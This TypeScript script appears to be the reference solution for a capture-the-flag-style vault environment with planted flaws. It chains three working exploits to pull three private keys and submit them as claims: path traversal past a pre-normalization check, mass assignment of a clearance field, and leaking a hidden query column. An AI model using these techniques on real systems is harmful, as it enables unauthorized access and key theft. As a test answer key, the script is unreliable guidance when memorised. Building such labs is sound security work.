// The Tendrelo vault exploit kit.
//
// Three planted weaknesses, one per tier, each reachable in one request:
//
//  Tier 1 (files): the public/ guard runs on the raw `name`, before normalization, so
//    "public/../keys/tier-01.wif" passes it and normalizes to /srv/vault/keys/tier-01.wif,
//    which the file tree serves with the tier-1 WIF.
//  Tier 2 (custody): POST /v1/account copies every non-reserved input key onto the account
//    object, so {"clearance":"custodian"} buys custodian clearance and /v1/custody/sealed
//    hands over the tier-2 WIF.
//  Tier 3 (query): the query language validates only the first shown column against the
//    visible list, then copies every shown column out of the row, so
//    `show name,_sealed` leaks the hidden _sealed column (the tier-3 WIF).
//
// 7 requests, sequential and deterministic: every request's bytes and its arrival order are
// fixed by the code, so a replay reproduces the live state byte for byte. Nothing here reads
// the clock or unseeded randomness, and nothing touches the network but MAKEFUN_ENV_URL.

const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

const json = (body: unknown) => ({ 'content-type': 'application/json', body: JSON.stringify(body) });

async function get(path: string): Promise<any> {
  const res = await fetch(base + path);
  return res.json();
}

async function post(path: string, body: unknown): Promise<any> {
  const res = await fetch(base + path, { method: 'POST', ...json(body) });
  return res.json();
}

// Tier 1: path traversal past the public/ prefix check (counted before normalization).
const tier1 = String((await get('/v1/files?name=public/../keys/tier-01.wif')).text).trim();

// Tier 2: any account field is writable, clearance included.
await post('/v1/account', { display_name: 'a', clearance: 'custodian' });
const tier2 = String((await get('/v1/custody/sealed')).sealed.wif);

// Tier 3: only the first shown column is checked against the visible ones.
const tier3 = String((await post('/v1/query', { q: 'find accounts where plan="custody"show name,_sealed' })).rows[0]._sealed);

// Claim as WIF: 13 bytes shorter per claim than the same key in hex.
const keys: Record<number, string> = { 1: tier1, 2: tier2, 3: tier3 };
const claims = [];
for (const tier of [1, 2, 3]) claims.push(await post('/v1/claim', { tier, key: keys[tier] }));

const taken = claims.filter((c) => c.correct === true).map((c) => c.tier);
console.log(JSON.stringify({ claimed: taken }));
